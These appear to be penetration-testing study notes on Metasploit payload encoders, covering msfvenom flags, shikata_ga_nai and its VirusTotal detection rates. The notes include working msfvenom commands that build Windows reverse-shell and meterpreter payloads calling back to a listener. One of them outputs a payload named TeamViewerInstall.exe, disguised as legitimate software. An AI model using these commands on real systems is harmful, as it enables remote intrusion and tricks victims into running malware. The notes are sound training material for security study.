# Encoders

## 1. What is an Encoder?
* An **encoder** changes the look of a payload without changing what it does.
* It helps payloads work on different CPU architectures (`x64`, `x86`, `sparc`, `ppc`, `mips`) and operating systems.
* It removes **bad characters** (like `\x00`) that can break or crash an exploit.
* In the past, encoders were used to hide from Antivirus (AV).
* Today, modern Antivirus programs detect encoded payloads easily, so encoders alone are not enough for AV bypass.

## 2. Old Tools vs New Tool
* **Before 2015:** Two separate tools were used together with a pipe (`|`):
  * `msfpayload` — to create the payload.
  * `msfencode` — to encode the payload.
* **After 2015:** Both tools were merged into one tool called **`msfvenom`**.
* Now, `msfvenom` creates and encodes payloads in a single command.

## 3. Useful `msfvenom` Examples
* **Without choosing an encoder manually (auto-encodes to remove `\x00`):**
  ```bash
  msfvenom -a x86 --platform windows -p windows/shell/reverse_tcp LHOST=127.0.0.1 LPORT=4444 -b "\x00" -f perl
  ```
* **With a specific encoder (`-e`):**
  ```bash
  msfvenom -a x86 --platform windows -p windows/shell/reverse_tcp LHOST=127.0.0.1 LPORT=4444 -b "\x00" -f perl -e x86/shikata_ga_nai
  ```
* **Create an `.exe` file with 10 encoding rounds (`-i 10`):**
  ```bash
  msfvenom -a x86 --platform windows -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=8080 -e x86/shikata_ga_nai -f exe -i 10 -o TeamViewerInstall.exe
  ```

## 4. Key Flags to Remember
* `-a` — CPU architecture (`x86`, `x64`).
* `--platform` — Target OS (`windows`, `linux`).
* `-p` — Payload name.
* `-b` — Bad characters to remove (example: `"\x00"`).
* `-e` — Encoder to use.
* `-i` — Number of times to repeat encoding (iterations).
* `-f` — Output format (`perl`, `exe`, etc.).
* `-o` — Output file name.

## 5. Checking Compatible Encoders in `msfconsole`
* After selecting an exploit and payload, run:
  ```bash
  show encoders
  ```
* Metasploit only shows encoders that match your chosen exploit and CPU architecture (for example, `x64` encoders for `x64` payloads).

## 6. Shikata Ga Nai (SGN) & VirusTotal Reality Check
* **`x86/shikata_ga_nai`** used to be the most famous encoder for avoiding AV detection.
* HTB tested an `.exe` encoded with SGN on VirusTotal:
  * **1 round:** **54 / 69** antivirus engines detected it.
  * **10 rounds (`-i 10`):** **52 / 65** antivirus engines detected it.
* You can scan payloads directly from the terminal using **`msf-virustotal`** (needs a free VirusTotal API key):
  ```bash
  msf-virustotal -k <API key> -f TeamViewerInstall.exe
  ```
* **Main Takeaway:** Do not rely on encoders alone to bypass modern Antivirus. Use them mainly for compatibility and removing bad characters.
